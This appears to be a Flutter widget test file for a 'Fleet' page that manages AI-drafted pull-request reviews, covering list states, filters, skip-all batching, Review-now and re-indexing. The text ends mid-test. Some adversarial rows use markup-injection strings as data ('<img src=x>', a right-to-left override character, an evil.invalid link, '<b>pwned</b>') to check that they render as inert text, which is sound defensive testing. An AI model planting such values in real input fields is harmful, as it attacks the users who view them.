import 'package:agent_portal/src/auth/capabilities.dart';
import 'package:agent_portal/src/gen/agent/v1/forge_registry.pb.dart';
import 'package:agent_portal/src/gen/agent/v1/review_fleet.pb.dart';
import 'package:fixnum/fixnum.dart';
import 'package:flutter/widgets.dart' show SizedBox;
import 'package:flutter_test/flutter_test.dart';
import 'package:grpc/grpc.dart';

import '../testkit/robots/fleet_robot.dart';
import 'fleet_spec.dart';

/// Layer-A widget tests for the Fleet page — iterates [fleetSpec]; each row is one
/// test. Covers the four list-load async states + a bare-gateway UNIMPLEMENTED
/// row, the filter bar, the sessions strip (Review-now dialog + enable toggle),
/// the detail pane (GetReview load / NotFound-unavailable / error-retry), the
/// edit/save flow with its dirty + locked gates, and the two mandatory
/// adversarial rows (exactly-one Approve on a double-click; inert remote image).
/// Each row arranges the fake, drives the page via its robot, then asserts the
/// recorded RPC (method + decoded request) and the widget outcome.
void main() {
  const listRpc = 'agent.v1.ReviewFleetService/ListReviews';
  const rosterRpc = 'agent.v1.ReviewFleetService/List';
  const getRpc = 'agent.v1.ReviewFleetService/GetReview';
  const approveRpc = 'agent.v1.ReviewFleetService/Approve';
  const skipRpc = 'agent.v1.ReviewFleetService/SkipReview';
  const skipManyRpc = 'agent.v1.ReviewFleetService/SkipReviews';
  const updateRpc = 'agent.v1.ReviewFleetService/UpdateReview';
  const reviewNowRpc = 'agent.v1.ReviewFleetService/ReviewNow';
  const setEnabledRpc = 'agent.v1.ReviewFleetService/SetEnabled';
  const putRpc = FleetRobot.put;
  const deleteRpc = FleetRobot.delete;

  ReviewSummary summary({
    String id = 'r1',
    String repo = 'owner__name',
    int pr = 7,
    String status = 'drafted',
    double risk = 0.42,
    int findings = 3,
    String approvedBy = '',
  }) =>
      ReviewSummary(
        approvedBy: approvedBy,
        reviewId: id,
        repo: repo,
        prNumber: Int64(pr),
        status: status,
        riskScore: risk,
        nFindings: findings,
        filesChanged: 2,
        additions: 10,
        deletions: 1,
      );

  FleetSession session({
    String id = 's1',
    String repo = 'owner__name',
    bool enabled = false,
    FleetIndexStatus? index,
  }) =>
      FleetSession(id: id, repo: repo, enabled: enabled, index: index);

  FleetIndexStatus indexed({
    String state = 'ready',
    String error = '',
    bool partial = false,
  }) =>
      FleetIndexStatus(
        state: state,
        baseSha: 'a' * 40,
        files: Int64(1234),
        partial: partial,
        error: error,
      );

  ForgeCard card(String id,
          {String kind = 'github',
          String encoding = 'owner_name',
          bool enabled = true}) =>
      ForgeCard(
          id: id,
          kind: kind,
          enabled: enabled,
          tokenRef: 'ghapp:42',
          repoEncoding: encoding);
  ForgeList cards(List<ForgeCard> cs) => ForgeList(forges: cs);

  ListReviewsReply reviews(List<ReviewSummary> rs) =>
      ListReviewsReply(reviews: rs);
  FleetSessionList roster(List<FleetSession> ss) => FleetSessionList(sessions: ss);
  SkipReviewsReply skipped(List<String> ids) => SkipReviewsReply(results: [
        for (final id in ids) SkipResult(reviewId: id, status: 'skipped'),
      ]);
  GetReviewReply body(String b, {bool truncated = false}) =>
      GetReviewReply(body: b, truncated: truncated);
  // A draft with its short versions and the body hash a save must send back.
  GetReviewReply withShort(String b,
          {String condensed = '- first point\n- second point\n',
          String oneLine = 'LGTM: one nit.',
          bool stale = false}) =>
      GetReviewReply(
        body: b,
        meta: ReviewSummary(oneLine: oneLine, hasCondensed: condensed.isNotEmpty),
        condensedBody: condensed,
        condensedStale: stale,
        bodySha256: 'sha-of-$b',
      );

  for (final row in fleetSpec.rows) {
    testWidgets('fleet ${row.label} — ${row.description}', (tester) async {
      final robot = await FleetRobot.create(tester);
      final fake = robot.fleet;
      FleetSession lastPut() => robot.log.last(putRpc)!.request as FleetSession;
      // Load with [ss] on the roster and [cs] as the forge cards, sessions open.
      Future<void> loadRoster(List<FleetSession> ss,
          {List<ForgeCard>? cs, Capabilities? caps}) async {
        fake.sessionListResponse = roster(ss);
        robot.forges.listResponse = cards(cs ?? [card('github-42')]);
        caps == null ? await robot.load() : await robot.loadWith(caps);
        await robot.expandSessions();
      }

      switch (row.label) {
        // ── list load: four async states + bare-gateway UNIMPLEMENTED ─────────
        case 'positive_loaded_lists_reviews':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.sessionListResponse = roster([session()]);
          await robot.load();
          expect(robot.isListLoaded, isTrue);
          expect(robot.reviewItemCount, greaterThanOrEqualTo(1));
          expect(robot.log.fired(listRpc), isTrue);
          expect(robot.log.fired(rosterRpc), isTrue);
          await robot.settle();

        case 'positive_subtitle_names_static_analysis':
          fake.listReviewsResponse = reviews([summary(findings: 3)]);
          await robot.load();
          expect(robot.textShown('3 static-analysis findings'), isTrue);
          expect(robot.textShown('lint findings'), isFalse);
          await robot.settle();

        case 'boundary_empty_list_no_items':
          fake.listReviewsResponse = reviews([]);
          await robot.load();
          expect(robot.isListLoaded, isTrue);
          expect(robot.reviewItemCount, 0);
          expect(robot.textShown('Inbox empty: no drafts await a decision.'),
              isTrue);
          await robot.settle();

        case 'corner_loading_shows_spinner':
          fake.listReviewsResponse = reviews([summary()]);
          fake.responseDelay = const Duration(milliseconds: 200);
          await robot.pumpLoading();
          expect(robot.showsSpinner, isTrue);
          expect(robot.isListLoaded, isFalse);
          await robot.pumpUntil(() => robot.isListLoaded, reason: 'drain load');
          await robot.settle();

        case 'negative_list_error_shows_retry':
          fake.failNext('ListReviews', const GrpcError.unavailable('down'));
          await robot.load();
          expect(robot.isError, isTrue);
          await robot.settle();

        case 'negative_unimplemented_not_connected':
          fake.failNext('ListReviews'); // default UNIMPLEMENTED
          await robot.load();
          expect(robot.isError, isTrue);
          expect(robot.textShown('Not connected to the fleet'), isTrue);
          await robot.settle();

        case 'positive_retry_recovers':
          fake.failNext('ListReviews', const GrpcError.unavailable('down'));
          await robot.load();
          expect(robot.isError, isTrue);
          fake.listReviewsResponse = reviews([summary()]);
          await robot.tapRetry();
          expect(robot.isListLoaded, isTrue);
          await robot.settle();

        // ── filter bar ─────────────────────────────────────────────────────────
        case 'positive_filter_by_repo':
          fake.listReviewsResponse =
              reviews([summary(id: 'r1', repo: 'acme__widgets')]);
          await robot.load();
          await robot.selectRepo('acme/widgets');
          final call = robot.log.last(listRpc);
          expect((call!.request as ListReviewsRequest).repo, 'acme__widgets');
          await robot.settle();

        case 'corner_repo_menu_from_roster_and_drafts':
          fake.listReviewsResponse = reviews([
            summary(id: 'r1', repo: 'randomizedcoder__xtcp2'),
            summary(id: 'r2', repo: 'randomizedcoder__xtcp2'),
          ]);
          fake.sessionListResponse =
              roster([session(repo: 'NixOS__nixpkgs')]);
          await robot.load();
          await robot.openRepoMenu();
          for (final label in [
            'all repos',
            'NixOS/nixpkgs',
            'randomizedcoder/xtcp2'
          ]) {
            expect(find.text(label, skipOffstage: false).hitTestable(),
                findsWidgets,
                reason: label);
          }
          expect(robot.textShown('randomizedcoder__xtcp2'), isTrue,
              reason: 'the list rows still show the stored key');
          await robot.pickRepo('NixOS/nixpkgs');
          await robot.settle();

        case 'boundary_all_repos_clears_filter':
          fake.listReviewsResponse =
              reviews([summary(id: 'r1', repo: 'acme__widgets')]);
          await robot.load();
          await robot.selectRepo('acme/widgets');
          await robot.selectRepo('all repos');
          final call = robot.log.last(listRpc);
          expect((call!.request as ListReviewsRequest).repo, '');
          await robot.settle();

        case 'adversarial_hostile_repo_name_is_text':
          const hostile = '<img src=x>\u202e__\nevil';
          fake.listReviewsResponse = reviews([summary(id: 'r1', repo: hostile)]);
          await robot.load();
          await robot.selectRepo('<img src=x>\u202e/\nevil');
          final call = robot.log.last(listRpc);
          expect((call!.request as ListReviewsRequest).repo, hostile);
          await robot.settle();

        case 'positive_filter_by_status':
          fake.listReviewsResponse = reviews([summary()]);
          await robot.load();
          await robot.selectStatus('approved');
          final call = robot.log.last(listRpc);
          expect((call!.request as ListReviewsRequest).status, 'approved');
          await robot.settle();

        case 'boundary_default_is_inbox':
          fake.listReviewsResponse = reviews([summary()]);
          await robot.load();
          final req = robot.log.last(listRpc)!.request as ListReviewsRequest;
          expect(req.status, '');
          expect(req.excludeStatus, ['posted', 'superseded', 'skipped']);
          await robot.settle();

        case 'positive_history_show_skipped':
          fake.listReviewsResponse = reviews([summary()]);
          await robot.load();
          await robot.selectView('History');
          await robot.selectStatus('skipped');
          final req = robot.log.last(listRpc)!.request as ListReviewsRequest;
          expect(req.status, 'skipped');
          expect(req.excludeStatus, ['drafted', 'approved']);
          await robot.settle();

        case 'corner_history_all_finished':
          fake.listReviewsResponse = reviews([summary()]);
          await robot.load();
          await robot.selectView('History');
          await robot.selectStatus('posted');
          await robot.selectStatus('all finished');
          final req = robot.log.last(listRpc)!.request as ListReviewsRequest;
          expect(req.status, '');
          expect(req.excludeStatus, ['drafted', 'approved']);
          await robot.settle();

        case 'corner_inbox_menu_offers_open_only':
          fake.listReviewsResponse = reviews([summary()]);
          await robot.load();
          await robot.tap('fleet.filter.status');
          await tester.pumpAndSettle();
          bool offered(String t) =>
              find.text(t, skipOffstage: false).hitTestable().evaluate().isNotEmpty;
          expect(offered('approved'), isTrue);
          for (final t in ['posted', 'skipped', 'superseded', 'all finished']) {
            expect(offered(t), isFalse, reason: '$t is not an Inbox status');
          }
          await tester.tap(find.text('approved', skipOffstage: false).hitTestable());
          await robot.settle();

        // ── Inbox | History ───────────────────────────────────────────────────
        case 'positive_history_lists_finished':
          fake.listReviewsResponse = reviews([summary()]);
          await robot.load();
          await robot.selectView('History');
          final req = robot.log.last(listRpc)!.request as ListReviewsRequest;
          expect(req.status, '');
          expect(req.excludeStatus, ['drafted', 'approved']);
          await robot.settle();

        case 'positive_history_is_read_only':
          fake.listReviewsResponse =
              reviews([summary(id: 'r1', status: 'superseded')]);
          fake.getReviewResponse = body('# Old body');
          await robot.load();
          await robot.selectView('History');
          await robot.selectReview('r1');
          expect(robot.detailLoaded, isTrue);
          expect(robot.exists('fleet.detail.approve'), isFalse);
          expect(robot.exists('fleet.detail.skip'), isFalse);
          expect(robot.segmentEnabled('Edit'), isFalse);
          expect(robot.textShown('read-only (superseded)'), isTrue);
          expect(robot.exists('fleet.skipAll'), isFalse);
          await robot.settle();

        case 'boundary_view_switch_resets_status':
          fake.listReviewsResponse = reviews([summary()]);
          await robot.load();
          await robot.selectStatus('approved');
          await robot.selectView('History');
          final req = robot.log.last(listRpc)!.request as ListReviewsRequest;
          expect(req.status, '');
          expect(robot.textShown('all finished'), isTrue);
          await robot.settle();

        case 'corner_repo_filter_shared_across_views':
          fake.listReviewsResponse =
              reviews([summary(repo: 'acme__widgets')]);
          await robot.load();
          await robot.selectRepo('acme/widgets');
          await robot.selectView('History');
          var req = robot.log.last(listRpc)!.request as ListReviewsRequest;
          expect(req.repo, 'acme__widgets');
          await robot.selectView('Inbox');
          req = robot.log.last(listRpc)!.request as ListReviewsRequest;
          expect(req.repo, 'acme__widgets');
          expect(req.excludeStatus, ['posted', 'superseded', 'skipped']);
          await robot.settle();

        // ── skip all shown ────────────────────────────────────────────────────
        case 'positive_skip_all_sends_shown_ids':
          fake.listReviewsResponse = reviews(
              [summary(id: 'r1'), summary(id: 'r2'), summary(id: 'r3')]);
          fake.skipReviewsResponse = skipped(['r1', 'r2', 'r3']);
          await robot.load();
          expect(robot.textShown('Skip all 3 shown'), isTrue);
          final lists = robot.log.countOf(listRpc);
          await robot.openSkipAll();
          expect(robot.textShown('Skip all 3 shown drafts?'), isTrue);
          await robot.confirmSkipAll();
          final req = robot.log.last(skipManyRpc)!.request as SkipReviewsRequest;
          expect(req.reviewIds, ['r1', 'r2', 'r3']);
          await robot.pumpUntil(() => robot.textShown('3 skipped'),
              reason: 'summary snack');
          await robot.pumpUntil(() => robot.log.countOf(listRpc) > lists,
              reason: 're-list after skip all');
          await robot.settle();

        case 'positive_confirm_fires_skip_reviews':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.skipReviewsResponse = skipped(['r1']);
          await robot.load();
          await robot.openSkipAll();
          expect(robot.log.fired(skipManyRpc), isFalse);
          await robot.confirmSkipAll();
          expect(robot.log.countOf(skipManyRpc), 1);
          await robot.settle();

        case 'positive_skip_all_cancel_no_rpc':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          await robot.load();
          await robot.openSkipAll();
          await robot.cancelSkipAll();
          expect(robot.exists('fleet.skipAll.confirm'), isFalse);
          expect(robot.log.fired(skipManyRpc), isFalse);
          await robot.settle();

        case 'corner_skip_all_partial_outcomes_summary':
          fake.listReviewsResponse = reviews(
              [summary(id: 'r1'), summary(id: 'r2'), summary(id: 'r3')]);
          fake.skipReviewsResponse = SkipReviewsReply(results: [
            SkipResult(reviewId: 'r1', status: 'skipped'),
            SkipResult(reviewId: 'r2', status: 'already_posted'),
            SkipResult(reviewId: 'r3', status: 'skipped'),
          ]);
          await robot.load();
          await robot.openSkipAll();
          await robot.confirmSkipAll();
          await robot.pumpUntil(
              () => robot.textShown('2 skipped, 1 already posted'),
              reason: 'mixed summary snack');
          await robot.settle();

        case 'corner_skip_all_hidden_when_empty':
          fake.listReviewsResponse = reviews([]);
          await robot.load();
          expect(robot.exists('fleet.skipAll'), isFalse);
          await robot.settle();

        case 'boundary_skip_all_hidden_in_history':
          fake.listReviewsResponse = reviews([summary(status: 'posted')]);
          await robot.load();
          expect(robot.exists('fleet.skipAll'), isTrue);
          await robot.selectView('History');
          expect(robot.reviewItemCount, 1);
          expect(robot.exists('fleet.skipAll'), isFalse);
          await robot.settle();

        case 'negative_skip_all_without_approve_role_hidden':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          await robot.loadWith(
              Capabilities.of(const ['read:review', 'read:fleet']));
          expect(robot.reviewItemCount, 1);
          expect(robot.exists('fleet.skipAll'), isFalse);
          await robot.settle();

        case 'negative_skip_all_error_snack':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.failNext(
              'SkipReviews', const GrpcError.permissionDenied('no approve'));
          await robot.load();
          final lists = robot.log.countOf(listRpc);
          await robot.openSkipAll();
          await robot.confirmSkipAll();
          await robot.pumpUntil(() => robot.textShown('Skip all failed'),
              reason: 'error snack');
          await robot.pumpUntil(() => robot.log.countOf(listRpc) > lists,
              reason: 're-list after a failure');
          await robot.settle();

        case 'adversarial_skip_all_only_shown_ids':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.skipReviewsResponse = skipped(['r1']);
          await robot.load();
          // A new draft lands on the server after the list was drawn.
          fake.listReviewsResponse =
              reviews([summary(id: 'r1'), summary(id: 'r9-new')]);
          await robot.openSkipAll();
          expect(robot.textShown('Skip all 1 shown drafts?'), isTrue);
          await robot.confirmSkipAll();
          final req = robot.log.last(skipManyRpc)!.request as SkipReviewsRequest;
          expect(req.reviewIds, ['r1']);
          await robot.settle();

        case 'adversarial_double_click_one_skip_all':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.skipReviewsResponse = skipped(['r1']);
          await robot.load();
          fake.responseDelay = const Duration(milliseconds: 200);
          await robot.openSkipAll();
          await robot.doubleConfirmSkipAll();
          expect(robot.log.countOf(skipManyRpc), 1);
          fake.responseDelay = Duration.zero;
          await robot.unmountAndSettle();

        case 'adversarial_skip_all_disabled_while_in_flight':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.skipReviewsResponse = skipped(['r1']);
          await robot.load();
          fake.responseDelay = const Duration(milliseconds: 300);
          await robot.openSkipAll();
          await robot.confirmSkipAll();
          expect(robot.buttonEnabled('fleet.skipAll'), isFalse,
              reason: 'disabled until the call returns');
          expect(robot.log.countOf(skipManyRpc), 1);
          fake.responseDelay = Duration.zero;
          await robot.unmountAndSettle();

        case 'corner_skip_all_at_cap_warns_older_remain':
          fake.listReviewsResponse =
              reviews([for (var i = 0; i < 500; i++) summary(id: 'r$i')]);
          await robot.load();
          await robot.openSkipAll();
          expect(robot.textShown('Skip all 500 shown drafts?'), isTrue);
          expect(
              find
                  .textContaining('Any that are stay in the Inbox')
                  .evaluate()
                  .isNotEmpty,
              isTrue);
          await robot.cancelSkipAll();
          expect(robot.log.fired(skipManyRpc), isFalse);
          await robot.settle();

        case 'corner_skip_all_over_batch_splits_calls':
          fake.listReviewsResponse =
              reviews([for (var i = 0; i < 501; i++) summary(id: 'r$i')]);
          fake.skipReviewsResponse = skipped(['x']);
          await robot.load();
          await robot.openSkipAll();
          await robot.confirmSkipAll();
          await robot.pumpUntil(() => robot.log.countOf(skipManyRpc) == 2,
              reason: 'second batch');
          final sizes = [
            for (final c in robot.log.forMethod(skipManyRpc))
              (c.request as SkipReviewsRequest).reviewIds.length
          ];
          expect(sizes, [500, 1]);
          await robot.pumpUntil(() => robot.textShown('2 skipped'),
              reason: 'one summed snack');
          await robot.settle();

        case 'corner_skip_all_confirm_names_repo':
          fake.listReviewsResponse = reviews([
            summary(id: 'r1', repo: 'acme__widgets'),
            summary(id: 'r2', repo: 'acme__widgets'),
          ]);
          fake.skipReviewsResponse = skipped(['r1', 'r2']);
          await robot.load();
          await robot.selectRepo('acme/widgets');
          await robot.openSkipAll();
          expect(
              find
                  .textContaining('listed in acme/widgets')
                  .evaluate()
                  .isNotEmpty,
              isTrue);
          await robot.confirmSkipAll();
          final req = robot.log.last(skipManyRpc)!.request as SkipReviewsRequest;
          expect(req.reviewIds, ['r1', 'r2']);
          await robot.settle();

        case 'corner_skip_all_with_status_filter':
          fake.listReviewsResponse = reviews([
            summary(id: 'd1', status: 'drafted'),
            summary(id: 'a1', status: 'approved'),
          ]);
          await robot.load();
          fake.listReviewsResponse = reviews([summary(id: 'a1', status: 'approved')]);
          await robot.selectStatus('approved');
          final listReq = robot.log.last(listRpc)!.request as ListReviewsRequest;
          expect(listReq.status, 'approved');
          fake.skipReviewsResponse = skipped(['a1']);
          await robot.openSkipAll();
          expect(robot.textShown('Skip all 1 shown drafts?'), isTrue);
          await robot.confirmSkipAll();
          final req = robot.log.last(skipManyRpc)!.request as SkipReviewsRequest;
          expect(req.reviewIds, ['a1'], reason: 'only the filtered ids');
          await robot.settle();

        case 'corner_skip_all_empty_reply_says_nothing':
          fake.listReviewsResponse = reviews([summary(id: 'r1')]);
          fake.skipReviewsResponse = SkipReviewsReply();
          await robot.load();
          await robot.openSkipAll();
          await robot.confirmSkipAll();
          await robot.pumpUntil(() => robot.textShown('Nothing skipped.'),
              reason: 'empty reply summary');
          await robot.settle();

        case 'adversarial_stale_view_reply_dropped':
          final inbox = reviews([summary(id: 'inbox-1', pr: 111)]);
          final history =
              reviews([summary(id: 'hist-1', pr: 999, status: 'posted')]);
          fake.listReviewsResponse = inbox;
          await robot.load();
          // History answers slowly; Inbox at once.
          fake.listReviewsAnswer = (req) async {
            if (req.excludeStatus.contains('drafted')) {
              await Future<void>.delayed(const Duration(seconds: 2));
              return history;
            }
            return inbox;
          };
          final before = robot.log.countOf(listRpc);
          await robot.tapView('History');
          await robot.tapView('Inbox');
          await robot.pumpUntil(() => robot.log.countOf(listRpc) >= before + 2,
              reason: 'both re-lists sent');
          await robot.real(
              () => Future<void>.delayed(const Duration(milliseconds: 2500)));
          await robot.settle();
          expect(
              find.textContaining('PR #999').evaluate().isEmpty, isTrue,
              reason: 'the stale History reply must not land under Inbox');
          expect(find.textContaining('PR #111').evaluate().isNotEmpty, isTrue);
          fake.listReviewsAnswer = null;

        case 'adversarial_stale_view_error_dropped':
          final inbox = reviews([summary(id: 'inbox-1', pr: 111)]);
          fake.listReviewsResponse = inbox;
          await robot.load();
          // History fails slowly; Inbox answers at once.
          fake.listReviewsAnswer = (req) async {
            if (req.excludeStatus.contains('drafted')) {
              await Future<void>.delayed(const Duration(seconds: 2));
              throw const GrpcError.unavailable('history down');
            }
            return inbox;
          };
          final before = robot.log.countOf(listRpc);
          await robot.tapView('History');
          await robot.tapView('Inbox');
          await robot.pumpUntil(() => robot.log.countOf(listRpc) >= before + 2,
              reason: 'both re-lists sent');
          await robot.real(
              () => Future<void>.delayed(const Duration(milliseconds: 2500)));
          await robot.settle();
          expect(robot.exists('fleet.error.retry'), isFalse,
              reason: 'the stale History error must not land under Inbox');
          expect(find.textContaining('PR #111').evaluate().isNotEmpty, isTrue);
          fake.listReviewsAnswer = null;

        case 'corner_unknown_status_stays_in_inbox':
          // A status the page doesn't know passes both views' exclude lists;
          // History drops it, Inbox keeps it.
          fake.listReviewsResponse = reviews([
            summary(id: 'h1', pr: 21, status: 'posted'),
            summary(id: 'u1', pr: 22, status: 'failed'),
          ]);
          await robot.load();
          expect(find.textContaining('PR #22').evaluate().isNotEmpty, isTrue,
              reason: 'Inbox shows the unknown status');
          await robot.selectView('History');
          expect(find.textContaining('PR #21').evaluate().isNotEmpty, isTrue);
          expect(find.textContaining('PR #22').evaluate().isEmpty, isTrue,
              reason: 'History lists only finished statuses');
          await robot.settle();

        case 'boundary_history_empty_says_none_finished':
          fake.listReviewsResponse = reviews([]);
          await robot.load();
          await robot.selectView('History');
          expect(robot.textShown('No finished drafts yet.'), isTrue);
          expect(robot.textShown('Inbox empty: no drafts await a decision.'),
              isFalse);
          await robot.settle();

        // ── list cap ──────────────────────────────────────────────────────────
        case 'positive_capped_list_says_newest':
          fake.listReviewsResponse =
              reviews([for (var i = 0; i < 500; i++) summary(id: 'r$i')]);
          await robot.load();
          expect(robot.exists('fleet.list.capped'), isTrue);
          expect(robot.textShown('Showing the newest 500; older ones may be hidden.'), isTrue);
          fake.listReviewsResponse = reviews([
            for (var i = 0; i < 500; i++) summary(id: 'h$i', status: 'posted')
          ]);
          await robot.selectView('History');
          expect(robot.exists('fleet.list.capped'), isTrue,
              reason: 'History says so too');
          await robot.settle();

        case 'boundary_under_cap_has_no_note':
          fake.listReviewsResponse =
              reviews([for (var i = 0; i < 499; i++) summary(id: 'r$i')]);
          await robot.load();
          expect(robot.exists('fleet.list.capped'), isFalse);
          await robot.settle();

        case 'positive_refresh_relists':
          fake.listReviewsResponse = reviews([summary()]);
          await robot.load();
          await robot.tapRefresh();
          expect(robot.log.countOf(listRpc), greaterThanOrEqualTo(2));
          await robot.settle();

        // ── sessions strip ──────────────────────────────────────────────────────
        case 'positive_review_now_opens_dialog':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse = roster([session(id: 's1')]);
          await robot.load();
          await robot.expandSessions();
          await robot.openReviewNow('s1');
          expect(robot.exists('fleet.reviewNow.prNumber'), isTrue);
          await robot.cancelReviewNow();
          await robot.settle();

        case 'positive_review_now_queues':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse = roster([session(id: 's1')]);
          fake.reviewNowResponse = ReviewNowReply()..accepted = true;
          await robot.load();
          await robot.expandSessions();
          await robot.openReviewNow('s1');
          await robot.queueReviewNow('42');
          final call = robot.log.last(reviewNowRpc);
          final req = call!.request as ReviewNowRequest;
          expect(req.sessionId, 's1');
          expect(req.prNumber.toInt(), 42);
          await robot.settle();

        case 'positive_review_now_pr_field_sent':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse = roster([session(id: 's1')]);
          fake.reviewNowResponse = ReviewNowReply()..accepted = true;
          await robot.load();
          await robot.expandSessions();
          await robot.openReviewNow('s1');
          await robot.queueReviewNow('123');
          final call = robot.log.last(reviewNowRpc);
          expect((call!.request as ReviewNowRequest).prNumber.toInt(), 123);
          await robot.settle();

        case 'positive_review_now_force_sent':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse = roster([session(id: 's1')]);
          fake.reviewNowResponse = ReviewNowReply()..accepted = true;
          await robot.load();
          await robot.expandSessions();
          await robot.openReviewNow('s1');
          await robot.queueReviewNow('42', force: true);
          final call = robot.log.last(reviewNowRpc);
          final req = call!.request as ReviewNowRequest;
          expect(req.prNumber.toInt(), 42);
          expect(req.force, isTrue);
          await robot.settle();

        case 'negative_review_now_unforced_by_default':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse = roster([session(id: 's1')]);
          fake.reviewNowResponse = ReviewNowReply()..accepted = true;
          await robot.load();
          await robot.expandSessions();
          await robot.openReviewNow('s1');
          await robot.queueReviewNow('42');
          final call = robot.log.last(reviewNowRpc);
          expect((call!.request as ReviewNowRequest).force, isFalse);
          await robot.settle();

        case 'positive_review_now_cancel_no_rpc':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse = roster([session(id: 's1')]);
          await robot.load();
          await robot.expandSessions();
          await robot.openReviewNow('s1');
          await robot.cancelReviewNow();
          expect(robot.exists('fleet.reviewNow.prNumber'), isFalse);
          expect(robot.log.fired(reviewNowRpc), isFalse);
          await robot.settle();

        case 'adversarial_review_now_non_numeric_no_rpc':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse = roster([session(id: 's1')]);
          await robot.load();
          await robot.expandSessions();
          await robot.openReviewNow('s1');
          await robot.queueReviewNow('not-a-number');
          expect(robot.log.fired(reviewNowRpc), isFalse);
          await robot.settle();

        case 'positive_toggle_enable':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse = roster([session(id: 's1', enabled: false)]);
          fake.setEnabledResponse = FleetSession()
            ..id = 's1'
            ..enabled = true;
          await robot.load();
          await robot.expandSessions();
          await robot.toggleEnable('s1');
          final call = robot.log.last(setEnabledRpc);
          final req = call!.request as FleetSetEnabledRequest;
          expect(req.id, 's1');
          expect(req.enabled, isTrue);
          await robot.settle();

        // ── repo index badge + Re-index ──────────────────────────────────────────
        case 'positive_index_chip_shows_state':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse =
              roster([session(id: 's1', enabled: true, index: indexed())]);
          await robot.load();
          await robot.expandSessions();
          expect(robot.exists('fleet.session.index.s1'), isTrue);
          final tip = robot.tooltipOf('fleet.session.index.s1')!;
          expect(tip, contains('Index: ready'));
          expect(tip, contains('base aaaaaaaaaaaa'));
          expect(tip, contains('1234 files'));
          expect(robot.exists('fleet.session.reindex.s1'), isTrue);
          await robot.settle();

        case 'negative_no_index_no_chip':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse = roster([session(id: 's1', enabled: true)]);
          await robot.load();
          await robot.expandSessions();
          expect(robot.exists('fleet.session.index.s1'), isFalse);
          expect(robot.exists('fleet.session.reindex.s1'), isFalse);
          await robot.settle();

        case 'corner_failed_index_names_error':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse = roster([
            session(
                id: 's1',
                enabled: true,
                index: indexed(state: 'failed', error: 'the checkout took too long'))
          ]);
          await robot.load();
          await robot.expandSessions();
          final tip = robot.tooltipOf('fleet.session.index.s1')!;
          expect(tip, contains('Index: failed'));
          expect(tip, contains('the checkout took too long'));
          await robot.settle();

        case 'adversarial_hostile_index_fields_inert':
          const hostile = '<b>x</b> [click](https://evil.invalid) \u202e';
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse = roster([
            session(
                id: 's1',
                enabled: true,
                index: indexed(state: 'pwned', error: hostile))
          ]);
          await robot.load();
          await robot.expandSessions();
          // An unknown state still gets a glyph (the waiting one), and the error
          // rides verbatim as plain tooltip text: nothing is rendered as markup.
          expect(robot.exists('fleet.session.index.s1'), isTrue);
          final tip = robot.tooltipOf('fleet.session.index.s1')!;
          expect(tip, contains('Index: pwned'));
          expect(tip, contains(hostile));
          await robot.settle();

        case 'positive_reindex_fires':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse =
              roster([session(id: 's1', enabled: true, index: indexed())]);
          fake.reindexResponse = FleetReindexReply()..outcome = 'queued';
          await robot.load();
          await robot.expandSessions();
          await robot.reindex('s1');
          final call = robot.log.last(FleetRobot.reindexRpc);
          expect((call!.request as FleetReindexRequest).id, 's1');
          await robot.pumpUntil(() => robot.textShown('Re-index of s1 queued.'),
              reason: 'the queued snack');
          await robot.settle();

        case 'boundary_reindex_too_soon_says_when':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse =
              roster([session(id: 's1', enabled: true, index: indexed())]);
          fake.reindexResponse = FleetReindexReply()
            ..outcome = 'too_soon'
            ..retryAfterSecs = 42;
          await robot.load();
          await robot.expandSessions();
          await robot.reindex('s1');
          await robot.pumpUntil(() => robot.textShown('try again in 42 s'),
              reason: 'the too-soon snack');
          await robot.settle();

        case 'corner_reindex_coalesced_says_rebuilds':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse =
              roster([session(id: 's1', enabled: true, index: indexed())]);
          fake.reindexResponse = FleetReindexReply()..outcome = 'coalesced';
          await robot.load();
          await robot.expandSessions();
          await robot.reindex('s1');
          await robot.pumpUntil(
              () => robot.textShown('s1 was already queued; that job now rebuilds.'),
              reason: 'the coalesced snack');
          await robot.settle();

        case 'boundary_reindex_busy_names_row':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse =
              roster([session(id: 's1', enabled: true, index: indexed())]);
          fake.reindexResponse = FleetReindexReply()..outcome = 'busy';
          await robot.load();
          await robot.expandSessions();
          await robot.reindex('s1');
          await robot.pumpUntil(
              () => robot.textShown('The index queue is full; s1 was not queued.'),
              reason: 'the busy snack names the row');
          await robot.settle();

        case 'adversarial_reindex_unknown_outcome_clipped':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse =
              roster([session(id: 's1', enabled: true, index: indexed())]);
          // An astral character straddles code unit 40: the clip keeps it whole.
          final hostile = '<b>pwned</b>${'x' * 27}😀${'x' * 10000}';
          fake.reindexResponse = FleetReindexReply()..outcome = hostile;
          await robot.load();
          await robot.expandSessions();
          await robot.reindex('s1');
          final shown = '<b>pwned</b>${'x' * 27}😀…';
          await robot.pumpUntil(
              () => robot.textShown('Re-index of s1: $shown.'),
              reason: 'the outcome shows as text, clipped');
          expect(robot.textShown('x' * 100), isFalse,
              reason: 'the rest of the outcome is cut');
          await robot.settle();

        case 'negative_disabled_row_no_reindex':
          fake.listReviewsResponse = reviews([]);
          fake.sessionListResponse =
